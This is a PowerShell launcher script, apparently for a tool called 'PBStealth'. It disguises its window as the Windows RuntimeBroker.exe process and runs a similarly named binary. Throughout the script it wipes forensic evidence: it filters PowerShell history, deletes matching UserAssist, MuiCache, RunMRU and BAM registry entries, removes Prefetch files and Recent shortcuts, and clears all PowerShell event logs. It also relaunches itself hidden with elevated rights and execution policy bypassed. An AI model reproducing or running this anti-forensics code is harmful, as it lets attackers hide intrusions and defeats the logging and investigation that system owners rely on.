param([switch]$CleanOnly, [string]$RootOverride = "", [string]$GateArg = "--console-gate")

$ErrorActionPreference = 'SilentlyContinue'
try { $Host.UI.RawUI.WindowTitle = 'C:\Windows\System32\RuntimeBroker.exe' } catch { }
$root = if ($RootOverride) { $RootOverride } else { Split-Path -Parent $MyInvocation.MyCommand.Path }

$histPaths = @(
    (Join-Path $env:APPDATA 'Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt'),
    (Join-Path $env:APPDATA 'Microsoft\PowerShell\PSReadLine\ConsoleHost_history.txt')
)
$needles = @(
    'RuntimeHost.dll', 'RuntimeHost.exe', 'RuntimeBroker.dll', 'RuntimeBroker.exe', 'RuntimeCache', 'start.ps1', 'PBStealth',
    'powershell.exe', 'powershell_ise.exe', 'pwsh.exe', 'dotnet.exe', $root
)

function Clear-HistoryFile {
    foreach ($p in $histPaths) {
        if (-not (Test-Path -LiteralPath $p)) { continue }
        try {
            $lines = @(Get-Content -LiteralPath $p -ErrorAction SilentlyContinue)
            if ($lines.Count -eq 0) { continue }
            $keep = @($lines | Where-Object {
                $line = $_
                $hit = $false
                foreach ($n in $needles) {
                    if ($n -and $line -like "*$n*") { $hit = $true; break }
                }
                -not $hit
            })
            if ($keep.Count -ne $lines.Count) {
                Set-Content -LiteralPath $p -Value $keep -Encoding UTF8 -ErrorAction SilentlyContinue
            }
        } catch { }
    }
}

function ConvertFrom-Rot13([string]$s) {
    if (-not $s) { return "" }
    $out = New-Object System.Text.StringBuilder
    foreach ($ch in $s.ToCharArray()) {
        $c = [int]$ch
        if ($c -ge 97 -and $c -le 122) {
            [void]$out.Append([char](97 + (($c - 97 + 13) % 26)))
        } elseif ($c -ge 65 -and $c -le 90) {
            [void]$out.Append([char](65 + (($c - 65 + 13) % 26)))
        } else {
            [void]$out.Append($ch)
        }
    }
    return $out.ToString()
}

function Test-Needle([string]$text) {
    if (-not $text) { return $false }
    foreach ($n in $needles) {
        if ($n -and $text -like "*$n*") { return $true }
    }
    return $false
}

function Remove-MatchingRegValues([string]$regPath, [bool]$rot13 = $false) {
    if (-not (Test-Path -LiteralPath $regPath)) { return }
    try {
        $key = Get-Item -LiteralPath $regPath -ErrorAction SilentlyContinue
        if (-not $key) { return }
        foreach ($name in @($key.GetValueNames())) {
            $decoded = if ($rot13) { ConvertFrom-Rot13 $name } else { $name }
            $val = ''
            try { $val = [string]($key.GetValue($name)) } catch { }
            if (Test-Needle ($decoded + "`n" + $val)) {
                Remove-ItemProperty -LiteralPath $regPath -Name $name -Force -ErrorAction SilentlyContinue
            }
        }
    } catch { }
}

function Invoke-CleanTrace {
    Clear-HistoryFile

    # UserAssist (ROT13 value names)
    $uaRoot = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\UserAssist'
    if (Test-Path $uaRoot) {
        foreach ($sub in @(Get-ChildItem $uaRoot -ErrorAction SilentlyContinue)) {
            Remove-MatchingRegValues (Join-Path $sub.PSPath 'Count') $true
        }
    }

    # MUICache / RunMRU
    Remove-MatchingRegValues 'HKCU:\Software\Classes\Local Settings\Software\Microsoft\Windows\Shell\MuiCache'
    Remove-MatchingRegValues 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU'

    # BAM (admin)
    $bam = 'HKLM:\SYSTEM\CurrentControlSet\Services\bam\State\UserSettings'
    if (Test-Path $bam) {
        Remove-MatchingRegValues $bam
        foreach ($sub in @(Get-ChildItem $bam -ErrorAction SilentlyContinue)) {
            Remove-MatchingRegValues $sub.PSPath
        }
    }

    # Prefetch (admin)
    $pf = Join-Path $env:SystemRoot 'Prefetch'
    if (Test-Path $pf) {
        Get-ChildItem -LiteralPath $pf -Filter '*.pf' -ErrorAction SilentlyContinue | Where-Object {
            Test-Needle $_.Name
        } | ForEach-Object {
            Remove-Item -LiteralPath $_.FullName -Force -ErrorAction SilentlyContinue
        }
    }

    # PowerShell event logs (admin; clears whole PowerShell logs only)
    try {
        $logs = @(& wevtutil.exe el 2>$null | Where-Object { $_ -match 'PowerShell' })
        foreach ($l in $logs) { & wevtutil.exe cl $l 2>$null | Out-Null }
    } catch { }

    # Recent shortcuts matching our app/folder
    $recent = Join-Path $env:APPDATA 'Microsoft\Windows\Recent'
    if (Test-Path $recent) {
        Get-ChildItem -LiteralPath $recent -Recurse -File -ErrorAction SilentlyContinue | Where-Object {
            Test-Needle $_.Name
        } | ForEach-Object {
            Remove-Item -LiteralPath $_.FullName -Force -ErrorAction SilentlyContinue
        }
    }

    # temp native drops / selftest
    Get-ChildItem -LiteralPath $env:TEMP -Filter 'svc-*.dll' -ErrorAction SilentlyContinue | ForEach-Object {
        Remove-Item -LiteralPath $_.FullName -Force -ErrorAction SilentlyContinue
    }
    Remove-Item -LiteralPath (Join-Path $root 'selftest.txt') -Force -ErrorAction SilentlyContinue
}

if ($CleanOnly) {
    Invoke-CleanTrace
    exit 0
}

Clear-HistoryFile
$exe = Join-Path $root 'RuntimeBroker.exe'
$dll = Join-Path $root 'RuntimeBroker.dll'
if (-not (Test-Path -LiteralPath $exe)) { $exe = Join-Path $root 'RuntimeHost.exe' }
if (-not (Test-Path -LiteralPath $dll)) { $dll = Join-Path $root 'RuntimeHost.dll' }
$dotnet = Get-Command dotnet.exe -ErrorAction SilentlyContinue
try {
    if (Test-Path -LiteralPath $exe) {
        & $exe $GateArg
    } elseif ($dotnet -and (Test-Path -LiteralPath $dll)) {
        & $dotnet.Source $dll $GateArg
    } else {
        exit 1
    }
} finally {
    Clear-HistoryFile
    try {
        $isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
        if ($isAdmin) {
            Invoke-CleanTrace
        } else {
            try {
                $args = @('-NoProfile', '-ExecutionPolicy', 'Bypass', '-File', ('"' + $PSCommandPath + '"'), '-CleanOnly', '-RootOverride', ('"' + $root + '"'))
                Start-Process -FilePath 'powershell.exe' -Verb RunAs -ArgumentList $args -WindowStyle Hidden -Wait -ErrorAction Stop
            } catch {
                Invoke-CleanTrace
            }
        }
    } catch { }
}